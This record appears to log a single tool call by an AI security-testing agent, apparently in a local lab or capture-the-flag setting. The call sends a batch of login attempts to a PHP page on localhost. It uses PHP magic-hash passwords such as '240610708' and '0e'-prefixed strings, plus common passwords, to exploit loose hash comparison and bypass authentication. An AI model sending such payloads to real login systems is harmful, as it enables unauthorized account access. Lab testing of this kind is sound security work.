# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"用 PHP 魔术哈希口令与常见口令批量尝试登录","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"form":{"password":"{{params(pw)}}"},"fuzztag":true,"max-body-size":1200,"max-requests":12,"method":"POST","timeout":15,"url":"http://127.0.0.1:32968/index.php","variables":{"pw":["240610708","QNKCDZO","aabg7XSs","aabC9RqS","0e1137126905","0e215962017","0e087386482136013740957780965295","0e678703625362188185747119782643","admin","password","vault","springfield"]}},"identifier":"try_magic_hash_logins"}
```

